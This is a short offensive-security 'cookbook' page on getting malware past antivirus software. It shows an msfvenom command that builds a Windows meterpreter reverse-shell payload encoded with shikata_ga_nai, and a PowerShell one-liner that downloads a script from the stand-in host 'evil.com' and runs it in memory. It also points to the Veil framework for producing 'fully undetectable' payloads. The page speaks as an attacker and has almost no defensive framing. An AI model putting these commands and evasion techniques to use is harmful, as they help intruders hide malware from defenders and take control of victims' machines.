# Advanced Cookbook: Evasion (Bypassing AV)

**Anti-Virus (AV) looks for "Signatures". We must change them.**

## 1. Encoding
Metasploit `msfvenom` creates known payloads. AV catches them instantly.
*   **Shikata Ga Nai:** An encoder that morphs the code.
    ```bash
    msfvenom -p windows/meterpreter/reverse_tcp ... -e x86/shikata_ga_nai -i 10
    ```
    *   *Note:* Modern AV is smart enough to decode this.

## 2. Living off the Land (LotL)
Don't download malware. Use tools already on Windows.
*   **PowerShell:**
    ```powershell
    IEX(New-Object Net.WebClient).downloadString('http://evil.com/payload.ps1')
    ```
    This runs malicious code purely in memory. No file touches the disk.

## 3. Veil Framework
A tool designed explicitly to generate FUD (Fully Undetectable) payloads by wrapping them in Go, Python, or Ruby.
